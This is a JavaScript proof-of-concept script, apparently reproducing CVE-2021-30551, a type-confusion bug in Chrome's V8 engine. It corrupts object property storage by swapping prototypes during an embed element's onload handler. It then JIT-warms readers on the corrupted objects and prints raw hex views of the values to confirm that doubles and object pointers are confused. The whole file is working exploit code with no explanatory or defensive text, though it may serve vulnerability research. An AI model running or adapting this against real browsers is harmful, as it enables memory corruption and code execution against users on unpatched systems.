// CVE-2021-30551: enumeration dedupes, so re-test the read with the reader
// warmed on object_2 itself (its own map), not only on object_1.
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('S5 ERR ' + m); return false; };

var buf = new ArrayBuffer(8);
var f64a = new Float64Array(buf);
var u64a = new BigUint64Array(buf);
var u32a = new Uint32Array(buf);
function ftou(f) { f64a[0] = f; return u64a[0]; }
function high32u(u) { u64a[0] = u; return u32a[1]; }
function low32u(u) { u64a[0] = u; return u32a[0]; }
function hex(x) { return x.toString(16); }
function su(v) {
  try { var u = ftou(v); return (typeof v) + '/' + Array.isArray(v) + '/' + hex(high32u(u)) + ':' + hex(low32u(u)); }
  catch (e) { return 'ERR ' + e.name; }
}

createCorruptedPair = (proto, value_1, value_2) => {
  setPropertyViaEmbed = (object, value, handler) => {
    const embed = document.createElement('embed');
    embed.onload = handler;
    embed.type = 'text/html';
    Object.setPrototypeOf(proto, embed);
    document.body.appendChild(embed);
    object.corrupted_prop = value;
    embed.remove();
  }
  const object_1 = { __proto__: proto };
  object_1.regular_prop = 1;
  setPropertyViaEmbed(object_1, value_2, () => {
    Object.setPrototypeOf(proto, null);
    object_1.corrupted_prop = value_1;
  });
  const object_2 = { __proto__: proto };
  object_2.regular_prop = 1;
  setPropertyViaEmbed(object_2, value_2, () => {
    Object.setPrototypeOf(proto, null);
    object_2.corrupted_prop = value_1;
    object_1.regular_prop = 1.1;
  });
  return [object_1, object_2];
}

double_arr = [1.1];
obj_arr = [double_arr, {}];
proto1 = {};
const [o1, o2] = createCorruptedPair(proto1, 1.1, obj_arr);
print('S5 pair ' + su(o2.corrupted_prop));

// warm the reader on object_2 only
readp = (o) => { return o.corrupted_prop; };
for (let i = 0; i < 200000; ++i) readp(o2);
try { print('S5 read(o2) ' + su(readp(o2))); } catch (e) { print('S5 read(o2) threw ' + e.name); }
try { print('S5 read(o1) ' + su(readp(o1))); } catch (e) { print('S5 read(o1) threw ' + e.name); }

// RCA shape, warm on the second object
var array = [1.1]; array.prop = 1;
proto2 = {};
const [b1, b2] = createCorruptedPair(proto2, array, 2261620.509803918);
jit = (o) => { return o.corrupted_prop[0]; };
try {
  for (let i = 0; i < 200000; ++i) jit(b2);
  print('S5 jit(b2) ' + su(jit(b2)));
  print('S5 jit(b1) ' + su(jit(b1)));
} catch (e) { print('S5 jit threw ' + e.name + ' ' + e.message); }
print('S5 done');
